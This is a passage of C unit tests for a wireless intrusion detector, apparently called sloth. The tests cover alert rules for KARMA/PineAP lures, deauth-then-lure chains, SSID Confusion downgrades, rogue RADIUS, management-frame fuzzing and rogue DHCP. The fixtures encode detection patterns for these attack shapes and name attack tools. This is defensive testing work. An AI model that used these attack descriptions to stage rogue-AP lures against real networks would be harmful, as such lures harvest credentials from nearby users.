    b->fp.flags  = AP_FP_FLAG_ESPRESSIF_OUI | AP_FP_FLAG_HT_PRESENT;
    alerts_update(&s);
    idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    if (idx >= 0) {
        ASSERT(strstr(s.alerts[idx].detail, "Marauder") == NULL);
        /* No tool matched: no provenance to export (#90). */
        ASSERT_STR(s.alerts[idx].sig_id, "");
    }
}

static void test_karma_two_ssids_no_fire(void) {
    /* Threshold is 3 — two SSIDs is benign (some APs do migrate). */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "homewifi", "homewifi-guest" };
    seed_karma_ap(&s, bssid, ssids, 2);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_KARMA_AP), -1);
}

static void test_karma_one_ssid_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "homewifi" };
    seed_karma_ap(&s, bssid, ssids, 1);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_KARMA_AP), -1);
}

/* A nearby station whose PNL names `n` of the candidate's advertised
 * SSIDs. Hand-seeded, like every other state fixture here. */
static void seed_karma_pnl(sloth_state_t *s, const uint8_t mac[6],
                           const char *const *ssids, int n) {
    pnl_client_t *cli = &s->pnl_clients[s->pnl_count++];
    memset(cli, 0, sizeof(*cli));
    memcpy(cli->mac, mac, 6);
    int cap = n < MAX_PNL_SSIDS_PER_CLI ? n : MAX_PNL_SSIDS_PER_CLI;
    for (int i = 0; i < cap; i++) snprintf(cli->ssids[i], 33, "%s", ssids[i]);
    cli->ssid_count = cap;
}

/* PNL-overlap enrichment (#30): when the KARMA BSSID's advertised SSIDs
 * match SSIDs nearby clients have probed for, the detail names the
 * overlap count — the "beacon-response" evidence. Two of them on ONE
 * station is the PineAP Beacon-Response shape, so this escalates, and
 * since #90 the detail also names the station that corroborated. */
static void test_karma_pnl_overlap_in_detail(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };
    seed_karma_ap(&s, bssid, ssids, 3);
    /* A nearby client whose PNL includes two of those SSIDs. */
    pnl_client_t *cli = &s.pnl_clients[s.pnl_count++];
    memset(cli, 0, sizeof(*cli));
    uint8_t cmac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    memcpy(cli->mac, cmac, 6);
    snprintf(cli->ssids[0], 33, "homewifi");
    snprintf(cli->ssids[1], 33, "ACME-Corp");
    cli->ssid_count = 2;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[idx].detail, "2 in client PNLs") != NULL);
    /* The operator has to be able to go look at the station, not just
     * trust a count (#90). */
    ASSERT(strstr(s.alerts[idx].detail,
                  "(2 on 02:aa:bb:cc:dd:ee)") != NULL);
    ASSERT(strstr(s.alerts[idx].detail, "uncorroborated") == NULL);
}

/* The union of every nearby client's PNL is not evidence about this
 * BSSID (#90, the issue's third problem bullet). One station that
 * remembers exactly one of the three advertised names is a fact about
 * the neighbourhood — common SSIDs are in everyone's list — so the
 * count is still reported and the finding stays an uncorroborated
 * WARN candidate. This fired CRIT before the change. */
static void test_karma_single_pnl_hit_is_uncorroborated(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };
    seed_karma_ap(&s, bssid, ssids, 3);
    uint8_t cmac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    const char *pnl[] = { "Starbucks" };
    seed_karma_pnl(&s, cmac, pnl, 1);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "uncorroborated") != NULL);
    /* Still reported — narrowing the gate must not hide the reading. */
    ASSERT(strstr(s.alerts[idx].detail, "1 in client PNLs") != NULL);
    /* ...and must not name a station as corroborating. */
    ASSERT(strstr(s.alerts[idx].detail, "02:aa:bb:cc:dd:ee") == NULL);
}

/* Two hits spread over two stations reach the union count the old gate
 * escalated on, while no single station asked for more than one. The
 * reported figure is 2 and the severity is still WARN — this is the
 * case that distinguishes "union > 0" from "one station >= 2", and it
 * is why the union count alone could never be the gate. */
static void test_karma_pnl_hits_spread_across_clients_no_escalation(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };
    seed_karma_ap(&s, bssid, ssids, 3);
    uint8_t mac_a[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0x01};
    uint8_t mac_b[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0x02};
    const char *pnl_a[] = { "homewifi" };
    const char *pnl_b[] = { "ACME-Corp" };
    seed_karma_pnl(&s, mac_a, pnl_a, 1);
    seed_karma_pnl(&s, mac_b, pnl_b, 1);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "2 in client PNLs") != NULL);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[idx].detail, "uncorroborated") != NULL);
}

/* Deauth-then-lure requires a *shared victim* (#90): someone deauthed
 * off a different BSSID who this candidate can independently be shown
 * to be luring, not any unrelated flood elsewhere in range — that was
 * the false-positive the issue reported ("does not establish a shared
 * victim or BSSID with this candidate"). A benign SSID-cycling AP plus
 * an unrelated deauth flood must not produce a chain alert. */
/* ── The two decisions review found uncovered (#90) ────────
 *
 * Both were verified undetected by mutation on the slice as built, and
 * both are the slice's OWN central choices — the kind a reviewer is
 * most likely to assume are tested because they are what the commit is
 * about. */

static void test_karma_confidence_keys_on_the_corroborated_station(void) {
    /* The one decision the builder made AGAINST its brief: the
       KARMA_W_PNL_OVERLAP confidence weight is paid for a SINGLE
       station reaching KARMA_PNL_CORROB_MIN, not for any hit in the
       client-PNL union. Mutating it back to `if (overlap > 0)` left the
       whole suite green.
       
       Union overlap without a corroborated station is the coincidence
       case: two clients each asking for one of the candidate's SSIDs.
       Paying 25 points for that reads as 45% sure of a lure, which is
       the overstatement this rule is being narrowed to remove. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };
    seed_karma_ap(&s, bssid, ssids, 3);

    /* Two clients, ONE matching SSID each: union overlap is 2, but no
       single station reaches the corroboration floor. */
    for (int c = 0; c < 2; c++) {
        pnl_client_t *cli = &s.pnl_clients[s.pnl_count++];
        memset(cli, 0, sizeof(*cli));
        cli->mac[0] = 0x02; cli->mac[5] = (uint8_t)(0x10 + c);
        snprintf(cli->ssids[0], 33, "%s", c == 0 ? "homewifi" : "ACME-Corp");
        cli->ssid_count = 1;
    }
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(i >= 0);
    if (i < 0) return;
    /* WARN, not CRIT: no corroborating station. */
    ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_WARN);
    /* And the overlap weight is NOT paid — the bare threshold weight is
       all the confidence there is. Asserted as the exact value so the
       mutation that adds 25 for a union hit cannot pass. */
    ASSERT_EQ((int)s.alerts[i].confidence, KARMA_W_SSID_THRESH);
}

/* ── IE-fingerprint collapse (#187 S4) ──────────────────────
 *
 * The signal the KARMA_AP rule was missing: across the SSIDs one BSSID
 * advertises, how many distinct IE fingerprints came back. It pays a
 * small confidence weight and never moves severity — see
 * KARMA_W_IE_COLLAPSE for why it is deliberately in the informational
 * tier. Every existing fixture here leaves ssid_history_fp[] zero, so
 * none of them is affected, which is also the third case below. */

static void test_karma_ie_collapse_pays_confidence_not_severity(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };
    seed_karma_ap(&s, bssid, ssids, 3);
    /* Three unrelated names, one security posture behind all of them. */
    beacon_ap_t *b = &s.beacon_aps[s.beacon_count - 1];
    for (int i = 0; i < 3; i++) b->ssid_history_fp[i] = 0x5a5a5a5au;
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(i >= 0);
    if (i < 0) return;
    /* The exact value, so a mutation that files this weight under a
       different one, or pays it twice, cannot pass. */
    ASSERT_EQ((int)s.alerts[i].confidence,
              KARMA_W_SSID_THRESH + KARMA_W_IE_COLLAPSE);
    ASSERT(strstr(s.alerts[i].detail, ", 1 IE fingerprint") != NULL);
    /* Still a WARN. Nothing ties this pattern to this radio: a BSS
       renamed over a long session shows exactly one posture too, so a
       collapse that escalated would make the commonest benign cause of
       a multi-SSID BSSID read as a confirmed lure. Seen to fail with
       `|| ie_collapse` added to the severity condition in
       rule_karma_ap(), which reddens this line alone. */
    ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_WARN);
    ASSERT(strstr(s.alerts[i].detail, "uncorroborated") != NULL);
}

static void test_karma_ie_variety_lowers_confidence(void) {
    /* The converse reading, and the sharper one (#187, owner decision
       2026-11-12): a BSSID whose advertised SSIDs carry genuinely
       different postures is doing something a single PineAP-style
       radio, which answers every name with one IE set, does not. It
       costs KARMA_W_IE_VARIETY (15) confidence and is named in the
       detail. A station corroborates here so the number sits clear of
       KARMA_CONF_MIN's clamp: 20 + 25 - 15 = 30, exact, so a mutation
       that drops the subtraction (45) or pays the collapse instead (55)
       reddens. Seen red with `confidence -= KARMA_W_IE_VARIETY` removed
       from rule_karma_ap(), then restored. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "corp", "corp-guest", "corp-iot" };
    seed_karma_ap(&s, bssid, ssids, 3);
    beacon_ap_t *b = &s.beacon_aps[s.beacon_count - 1];
    b->ssid_history_fp[0] = 0x11111111u;
    b->ssid_history_fp[1] = 0x22222222u;
    b->ssid_history_fp[2] = 0x33333333u;
    pnl_client_t *cli = &s.pnl_clients[s.pnl_count++];
    memset(cli, 0, sizeof(*cli));
    cli->mac[0] = 0x02; cli->mac[5] = 0x10;
    snprintf(cli->ssids[0], 33, "corp");
    snprintf(cli->ssids[1], 33, "corp-guest");
    cli->ssid_count = 2;
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(i >= 0);
    if (i < 0) return;
    ASSERT_EQ((int)s.alerts[i].confidence,
              KARMA_W_SSID_THRESH + KARMA_W_PNL_OVERLAP - KARMA_W_IE_VARIETY);
    ASSERT(strstr(s.alerts[i].detail, ", 3 IE fingerprints +IE variety")
           != NULL);
    /* Confidence only: the corroborating station still makes it CRIT. */
    ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_CRIT);
}

static void test_karma_uniform_ies_cost_no_confidence(void) {
    /* The same corroborated candidate with one posture behind every
       name: no variety, no subtraction, no marker. Seen red with the
       variety test widened to `ie_fps >= 1`, then restored. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "corp", "corp-guest", "corp-iot" };
    seed_karma_ap(&s, bssid, ssids, 3);
    beacon_ap_t *b = &s.beacon_aps[s.beacon_count - 1];
    for (int k = 0; k < 3; k++) b->ssid_history_fp[k] = 0x5a5a5a5au;
    pnl_client_t *cli = &s.pnl_clients[s.pnl_count++];
    memset(cli, 0, sizeof(*cli));
    cli->mac[0] = 0x02; cli->mac[5] = 0x10;
    snprintf(cli->ssids[0], 33, "corp");
    snprintf(cli->ssids[1], 33, "corp-guest");
    cli->ssid_count = 2;
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(i >= 0);
    if (i < 0) return;
    ASSERT_EQ((int)s.alerts[i].confidence,
              KARMA_W_SSID_THRESH + KARMA_W_PNL_OVERLAP + KARMA_W_IE_COLLAPSE);
    ASSERT(strstr(s.alerts[i].detail, "IE variety") == NULL);
}

static void test_karma_unknown_fingerprints_state_nothing(void) {
    /* An AP whose fingerprints were never recorded must produce no IE
       clause at all. "0 IE fingerprints" would read as an observation
       about the AP rather than about sloth's coverage, and a bare "1"
       from counting only the known entries would be the invented
       collapse karma_ie_distinct_fp() refuses. Seen to fail with the
       `else if (ie_fps > 1)` branch in rule_karma_ap() changed to
       `else`, which appends ", 0 IE fingerprints" here. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };
    seed_karma_ap(&s, bssid, ssids, 3);   /* ssid_history_fp[] left 0 */
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(i >= 0);
    if (i < 0) return;
    ASSERT(strstr(s.alerts[i].detail, "IE fingerprint") == NULL);
    ASSERT(strstr(s.alerts[i].detail, "IE variety") == NULL);
    ASSERT_EQ((int)s.alerts[i].confidence, KARMA_W_SSID_THRESH);
}

static void test_karma_detail_names_the_corroborating_station(void) {
    /* karma_pnl_client_hits() reports WHICH station corroborated, and
       the detail prints it. Review mutated `memcpy(best_sta_out,
       cli->mac, 6)` to copy pnl_clients[0].mac instead and nothing
       noticed, because every existing fixture makes the corroborating
       client the FIRST one — so "a MAC is printed" passed while "the
       right MAC is printed" was never tested.
       
       Here the corroborating station is deliberately the SECOND client,
       and the first is a decoy with no matching SSIDs at all. Naming the
       wrong station sends an operator to the wrong device. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };
    seed_karma_ap(&s, bssid, ssids, 3);

    /* Decoy first: nothing this candidate advertises. */
    pnl_client_t *decoy = &s.pnl_clients[s.pnl_count++];
    memset(decoy, 0, sizeof(*decoy));
    uint8_t dmac[6] = {0x02,0x00,0x00,0x00,0x00,0x01};
    memcpy(decoy->mac, dmac, 6);
    snprintf(decoy->ssids[0], 33, "somewhere-else");
    decoy->ssid_count = 1;

    /* The real corroborator, second, with two matching SSIDs. */
    pnl_client_t *cli = &s.pnl_clients[s.pnl_count++];
    memset(cli, 0, sizeof(*cli));
    uint8_t cmac[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    memcpy(cli->mac, cmac, 6);
    snprintf(cli->ssids[0], 33, "homewifi");
    snprintf(cli->ssids[1], 33, "ACME-Corp");
    cli->ssid_count = 2;

    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(i >= 0);
    if (i < 0) return;
    ASSERT_EQ((int)s.alerts[i].sev, (int)ALERT_SEV_CRIT);
    ASSERT(strstr(s.alerts[i].detail, "02:aa:bb:cc:dd:ee") != NULL);
    /* And NOT the decoy, which is what the mutation would print. */
    ASSERT(strstr(s.alerts[i].detail, "02:00:00:00:00:01") == NULL);
}

static void test_karma_alert_key_is_the_shared_one(void) {
    /* The dashboard badge finds this alert by key to read its severity
       (#90). Both sides build the key through karma_alert_key(), and
       this is the half that pins a FIRED alert really carrying what that
       function produces. The badge predicate itself is WITH_NCURSES-only;
       since #116 the suite links it, and tests/test_karma.c ::
       test_dashboard_badges_only_a_crit_karma_lure asserts the badge. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };
    seed_karma_ap(&s, bssid, ssids, 3);
    alerts_update(&s);
    int i = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(i >= 0);
    if (i < 0) return;
    char want[ALERT_KEY_LEN];
    karma_alert_key(bssid, want, sizeof(want));
    ASSERT_STR(s.alerts[i].key, want);
    ASSERT_STR(want, "karma:00:11:22:33:44:55");
}

static void test_karma_unrelated_deauth_flood_no_chain(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };
    seed_karma_ap(&s, bssid, ssids, 3);
    uint8_t victim[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    add_deauth_flood(&s, victim);          /* different BSSID, no link to candidate */
    s.deauth_victims[0].flood_last = time(NULL);   /* live flood */
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "deauth-then-lure") == NULL);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

/* A real chain: the deauthed victim has since associated with the
 * candidate — the lure worked. Uses assoc evidence rather than PNL
 * overlap so this test isolates the deauth-chain signal from the
 * PNL-overlap signal covered by test_karma_pnl_overlap_in_detail. */
static void test_karma_deauth_then_lure_shared_victim_in_detail(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "netA", "netB", "netC" };   /* nobody's PNL */
    seed_karma_ap(&s, bssid, ssids, 3);
    uint8_t victim[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    add_deauth_flood(&s, victim);          /* deauthed off a different BSSID */
    s.deauth_victims[0].flood_last = time(NULL) - 10;
    add_assoc_entry(&s, victim, bssid, "netA");   /* now sitting on the candidate */
    s.assocs[0].last_seen = time(NULL);            /* after the flood */
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "deauth-then-lure") != NULL);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

static void test_karma_stale_deauth_no_chain_note(void) {
    /* A deauth flood well outside the 60s window must not be correlated. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    const char *ssids[] = { "homewifi", "Starbucks", "ACME-Corp" };
    seed_karma_ap(&s, bssid, ssids, 3);
    uint8_t victim[6] = {0x02,0xaa,0xbb,0xcc,0xdd,0xee};
    add_deauth_flood(&s, victim);
    s.deauth_victims[0].flood = 0;
    s.deauth_victims[0].flood_last = time(NULL) - 300;   /* stale */
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_KARMA_AP);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, "deauth-then-lure") == NULL);
}

/* ── SSID Confusion / RSN downgrade (CVE-2023-52424, #32) ── */

/* Like add_beacon but sets the RSN posture fields the downgrade
 * detector keys on. */
static void add_beacon_rsn(sloth_state_t *s, const char *ssid,
                           const uint8_t bssid[6], const char *enc,
                           const char *pairwise, int mfp) {
    add_beacon(s, ssid, bssid, enc);
    beacon_ap_t *b = &s->beacon_aps[s->beacon_count - 1];
    snprintf(b->pairwise, sizeof(b->pairwise), "%s", pairwise);
    b->mfp = mfp;
}

static void test_ssid_confusion_wpa3_to_wpa2_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t legit[6] = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t spoof[6] = {0xde,0xad,0xbe,0x00,0x00,0x02};
    add_beacon_rsn(&s, "CORP", legit, "WPA3", "GCMP", 2);   /* SAE, MFP required */
    add_beacon_rsn(&s, "CORP", spoof, "WPA2", "CCMP", 0);   /* PSK, MFP off */
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_SSID_CONFUSION);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

static void test_ssid_confusion_identical_posture_no_fire(void) {
    /* Legit multi-VAP: same SSID, same RSN posture across BSSIDs. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t b[6] = {0xaa,0xbb,0xcc,0x00,0x00,0x02};
    add_beacon_rsn(&s, "CORP", a, "WPA2", "CCMP", 2);
    add_beacon_rsn(&s, "CORP", b, "WPA2", "CCMP", 2);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SSID_CONFUSION), -1);
}

static void test_ssid_confusion_mfp_drop_fires(void) {
    /* Same generation + cipher, but MFP required -> disabled = +4. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t legit[6] = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t spoof[6] = {0xde,0xad,0xbe,0x00,0x00,0x02};
    add_beacon_rsn(&s, "CORP", legit, "WPA2", "CCMP", 2);
    add_beacon_rsn(&s, "CORP", spoof, "WPA2", "CCMP", 0);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_SSID_CONFUSION) >= 0);
}

static void test_ssid_confusion_enterprise_akm_downgrade_fires(void) {
    /* Same SSID, same enc generation (WPA2), but 802.1X-Enterprise
     * cloned as PSK — the eaphammer rogue-RADIUS lure (#31 sub-signal).
     * The generational check scores 0 here; the AKM check catches it. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t ent[6]  = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t rogue[6]= {0xde,0xad,0xbe,0x00,0x00,0x02};
    add_beacon_rsn(&s, "CORP-WIFI", ent,   "WPA2", "CCMP", 1);
    add_beacon_rsn(&s, "CORP-WIFI", rogue, "WPA2", "CCMP", 1);
    snprintf(s.beacon_aps[0].akm, sizeof(s.beacon_aps[0].akm), "802.1X");
    snprintf(s.beacon_aps[1].akm, sizeof(s.beacon_aps[1].akm), "PSK");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_SSID_CONFUSION) >= 0);
}

static void test_ssid_confusion_enterprise_both_8021x_no_fire(void) {
    /* Legit enterprise multi-VAP: same SSID, both 802.1X. No downgrade. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t b[6] = {0xaa,0xbb,0xcc,0x00,0x00,0x02};
    add_beacon_rsn(&s, "CORP-WIFI", a, "WPA2", "CCMP", 1);
    add_beacon_rsn(&s, "CORP-WIFI", b, "WPA2", "CCMP", 1);
    snprintf(s.beacon_aps[0].akm, sizeof(s.beacon_aps[0].akm), "802.1X");
    snprintf(s.beacon_aps[1].akm, sizeof(s.beacon_aps[1].akm), "802.1X");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SSID_CONFUSION), -1);
}

static void test_ssid_confusion_different_ssid_no_fire(void) {
    /* Downgraded posture but different SSID — not a confusion attack. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t a[6] = {0xaa,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t b[6] = {0xde,0xad,0xbe,0x00,0x00,0x02};
    add_beacon_rsn(&s, "CORP",  a, "WPA3", "GCMP", 2);
    add_beacon_rsn(&s, "GUEST", b, "WPA2", "CCMP", 0);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SSID_CONFUSION), -1);
}

static void test_ssid_confusion_open_weak_side_defers_to_twin(void) {
    /* OPEN as the weak side is rule_evil_twin's job, not this rule —
     * the downgrade rule requires the weak side to still be protected. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t legit[6] = {0xa8,0xbb,0xcc,0x00,0x00,0x01};
    uint8_t spoof[6] = {0xde,0xad,0xbe,0x00,0x00,0x02};
    add_beacon_rsn(&s, "CORP", legit, "WPA3", "GCMP", 2);
    add_beacon_rsn(&s, "CORP", spoof, "OPEN", "",     0);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_SSID_CONFUSION), -1);
    /* ...but the evil-twin rule still catches the OPEN-vs-strong twin. */
    ASSERT(find_alert(&s, ALERT_TYPE_EVIL_TWIN) >= 0);
}

/* ── Management-frame fuzzing (#33) ──────────────────────── */

static beacon_ap_t *add_fuzz_beacon(sloth_state_t *s, const uint8_t bssid[6],
                                    int overruns, int oversize, int trunc_rsn) {
    add_beacon(s, "NetGear", bssid, "WPA2");
    beacon_ap_t *b = &s->beacon_aps[s->beacon_count - 1];
    b->fuzz_ie_overruns   = (uint16_t)overruns;
    b->fuzz_oversize_ssid = (uint16_t)oversize;
    b->fuzz_truncated_rsn = (uint16_t)trunc_rsn;
    /* #269: MGMT_FUZZ needs mgmt.fuzz_min_frames (default 3) frames
     * heard before it may fire at all; these tests are about the
     * score thresholds, not the floor, so pick a count well clear of
     * it. */
    b->frame_count = 100;
    return b;
}

static void test_mgmt_fuzz_crit_at_five(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xba,0xad,0xf0,0x0d,0x00,0x01};
    add_fuzz_beacon(&s, bssid, 3, 1, 1);   /* score 5 */
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MGMT_FUZZ);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

static void test_mgmt_fuzz_warn_at_three(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xba,0xad,0xf0,0x0d,0x00,0x02};
    add_fuzz_beacon(&s, bssid, 0, 3, 0);   /* score 3 */
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_MGMT_FUZZ);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

static void test_mgmt_fuzz_clean_no_fire(void) {
    /* Well-formed AP — all counters zero, no alert. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xba,0xad,0xf0,0x0d,0x00,0x03};
    add_fuzz_beacon(&s, bssid, 0, 0, 0);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MGMT_FUZZ), -1);
}

static void test_mgmt_fuzz_below_warn_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t bssid[6] = {0xba,0xad,0xf0,0x0d,0x00,0x04};
    add_fuzz_beacon(&s, bssid, 1, 1, 0);   /* score 2 < WARN */
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_MGMT_FUZZ), -1);
}

/* ── Rogue-RADIUS / weak EAP (#31) ───────────────────────── */

static void test_rogue_radius_weak_method_crit(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    rogue_radius_ap_t *r = &s.rogue_radius[s.rogue_radius_count++];
    memset(r, 0, sizeof(*r));
    uint8_t b[6] = {0xde,0xad,0xbe,0xef,0x00,0x01};
    memcpy(r->bssid, b, 6);
    r->weak_method = 1;
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ROGUE_RADIUS);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

static void test_rogue_radius_identity_leak_warn(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    rogue_radius_ap_t *r = &s.rogue_radius[s.rogue_radius_count++];
    memset(r, 0, sizeof(*r));
    uint8_t b[6] = {0xde,0xad,0xbe,0xef,0x00,0x02};
    memcpy(r->bssid, b, 6);
    r->identity_leaks = 2;    /* leak only, no weak method */
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ROGUE_RADIUS);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

static void test_rogue_radius_clean_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    rogue_radius_ap_t *r = &s.rogue_radius[s.rogue_radius_count++];
    memset(r, 0, sizeof(*r));
    uint8_t b[6] = {0xde,0xad,0xbe,0xef,0x00,0x03};
    memcpy(r->bssid, b, 6);
    /* PEAP only, no weak method, no leak. */
    r->eap_types_seen = (1u << 25);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ROGUE_RADIUS), -1);
}

/* ── Rogue DHCP ──────────────────────────────────────────── */

static void add_dhcp_event(sloth_state_t *s, const char *mac,
                            const char *server_ip, uint8_t msg_type) {
    if (s->dhcp_event_count >= MAX_DHCP_EVENTS) return;
    dhcp_event_t *e = &s->dhcp_events[s->dhcp_event_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->mac,       sizeof(e->mac),       "%s", mac);
    snprintf(e->server_ip, sizeof(e->server_ip), "%s", server_ip);
    e->msg_type  = msg_type;
    e->last_seen = time(NULL);
}

static void test_rogue_dhcp_single_server_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
